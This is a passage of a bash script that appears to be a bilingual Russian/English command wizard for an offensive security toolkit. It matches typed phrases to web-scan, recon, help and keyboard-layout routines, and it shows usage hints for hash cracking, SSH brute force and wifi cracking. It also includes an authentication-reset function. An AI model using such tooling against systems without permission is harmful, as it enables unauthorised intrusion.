    elif [[ "$low" =~ site|web|http|url|sql|sqli|xss|pentest|nikto|wpscan|wordpress|сайт|веб|инъекц|пентест|запентестить ]]; then
        wizard_web "$target"
    elif [[ "$low" =~ port|scan|recon|host|whois|ping|traceroute|trace|dns|info|target|порт|скан|разведк|nmap|проверь|пинг|инфо ]]; then
        wizard_recon "$target"
    elif [[ "$low" =~ help|menu|man|помощ|справка|меню|что[[:space:]]+делать|как[[:space:]]+пользов ]]; then
        cmd_help
    elif [[ "$low" =~ keyboard|russian|layout|cyrillic|lang|русск|раскладк|клавиатур|кириллиц ]]; then
        fix_russian
    else
        err "Не понял (not understood): «$cmd»"
        printf ' EN:  "crack hash <hash>"  "scan site <url>"  "scan host <ip>"  "brute ssh <ip>"  "wifi"  "help"\n'
        printf ' RU:  "расшифровать хеш <хеш>"  "просканировать сайт <url>"  "взломать wifi"\n'
        pause
    fi
    return 0
}

# ===========================================================================
# 9. СБРОС АВТОРИЗАЦИИ
# ===========================================================================
reset_auth() {
    rm -f "$AUTH_FILE"
    # Пересоздаём состояние, хеши остаются без изменений
    init_state
    clear
    warn "Авторизация сброшена. При следующем запуске будет запрошен новый пароль."
    pause
    exit 0
}